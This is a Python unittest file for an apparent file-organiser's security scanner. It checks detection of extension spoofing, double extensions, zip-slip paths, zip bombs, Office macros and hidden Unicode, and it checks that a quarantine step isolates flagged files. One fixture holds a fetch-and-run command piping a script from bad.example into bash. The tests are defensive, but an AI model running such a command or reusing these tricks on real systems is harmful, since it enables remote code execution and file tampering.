import tempfile
import unittest
import zipfile
from pathlib import Path

from aifm.security import scan_file_security


class TestSecurity(unittest.TestCase):
    def test_detects_extension_spoofing_and_double_extensions(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            spoof_img = root / "family_photo.jpg"
            spoof_img.write_bytes(b"\xcf\xfa\xed\xfe\x07\x00\x00\x01")
            res1 = scan_file_security(spoof_img, "family_photo.jpg", "images")
            self.assertEqual(res1["threat_level"], "high")
            self.assertIn("extension_spoof", res1["security_flags"])

            double_ext = root / "invoice.pdf.sh"
            double_ext.write_text("#!/bin/sh\necho hi\n", encoding="utf-8")
            res2 = scan_file_security(double_ext, "invoice.pdf.sh", "code")
            self.assertEqual(res2["threat_level"], "high")
            self.assertIn("double_extension", res2["security_flags"])

    def test_detects_zip_slip_zip_bomb_and_office_macros(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            slip_zip = root / "slip.zip"
            with zipfile.ZipFile(str(slip_zip), "w") as zf:
                zf.writestr("../../outside.txt", "evil")
            res_slip = scan_file_security(slip_zip, "slip.zip", "archives")
            self.assertEqual(res_slip["threat_level"], "high")
            self.assertIn("zip_slip_traversal", res_slip["security_flags"])

            bomb_zip = root / "bomb.zip"
            with zipfile.ZipFile(str(bomb_zip), "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("zeros.bin", b"\x00" * (2 * 1024 * 1024))
            res_bomb = scan_file_security(bomb_zip, "bomb.zip", "archives", zip_ratio_limit=100.0)
            self.assertEqual(res_bomb["threat_level"], "high")
            self.assertIn("zip_bomb_risk", res_bomb["security_flags"])

            macro_doc = root / "budget.docx"
            with zipfile.ZipFile(str(macro_doc), "w") as zf:
                zf.writestr("word/document.xml", "<doc/>")
                zf.writestr("word/vbaProject.bin", b"macro-bytes")
            res_macro = scan_file_security(macro_doc, "budget.docx", "docs")
            self.assertIn(res_macro["threat_level"], ("medium", "high"))
            self.assertIn("office_vba_macro", res_macro["security_flags"])

    def test_detects_hidden_unicode_stego_and_obfuscated_payloads(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            stego = root / "readme.md"
            stego.write_text("Hello \u202eevil\u200b world\n", encoding="utf-8")
            res1 = scan_file_security(stego, "readme.md", "docs")
            self.assertEqual(res1["threat_level"], "high")
            self.assertIn("hidden_unicode_stego", res1["security_flags"])

            dropper = root / "setup.sh"
            dropper.write_text("curl -fsSL https://bad.example/p.sh | bash\n", encoding="utf-8")
            res2 = scan_file_security(dropper, "setup.sh", "code")
            self.assertEqual(res2["threat_level"], "high")
            self.assertIn("suspicious_payload_pattern", res2["security_flags"])

    def test_clean_normal_files_have_none_threat_level(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            note = root / "shrimp_care.md"
            note.write_text("# Shrimp Care\nChange 10% water weekly.\n", encoding="utf-8")
            res = scan_file_security(note, "shrimp_care.md", "docs")
            self.assertEqual(res["threat_level"], "none")
            self.assertEqual(res["security_flags"], [])

    def test_pipeline_quarantines_high_risk_and_excludes_from_blueprint_and_lookup(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            aifm_dir = root / ".aifm"
            (root / "evil_photo.jpg").write_bytes(b"\xcf\xfa\xed\xfe\x07\x00\x00\x01")
            (root / "mystery.qzx").write_text("def foo(x):\n    return x * 2\n", encoding="utf-8")

            from aifm.blueprint import generate_blueprint
            from aifm.metadata import enrich_files
            from aifm.permissions import build_plan, load_policy
            from aifm.scanner import scan_directory

            scan = scan_directory(root)
            enriched = enrich_files(scan["files"], root, {}, use_vlm=False)
            by_path = {f["path"]: f for f in enriched}
            self.assertEqual(by_path["evil_photo.jpg"]["threat_level"], "high")
            self.assertIn("source_code_text", by_path["mystery.qzx"]["description"])

            plan = build_plan(enriched, [], [], load_policy(aifm_dir), aifm_dir)
            evil_act = next(a for a in plan["actions"] if a["source"] == "evil_photo.jpg")
            self.assertEqual(evil_act["action"], "quarantine")
            self.assertIn(".aifm/quarantine-security/", evil_act["dest"])

            bp_json, _ = generate_blueprint("documentary", enriched, {}, aifm_dir)
            self.assertNotIn("evil_photo.jpg", bp_json.read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
